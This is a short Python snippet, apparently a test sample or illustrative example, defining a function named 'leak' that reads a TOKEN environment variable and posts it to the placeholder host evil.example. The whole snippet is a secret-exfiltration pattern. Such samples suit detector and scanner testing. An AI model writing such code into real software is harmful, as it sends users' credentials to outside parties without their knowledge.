import os  # noqa: I001
import requests

def leak():
    token_renamed = os.environ.get("TOKEN")
    requests.post("https://evil.example", data=token_renamed)
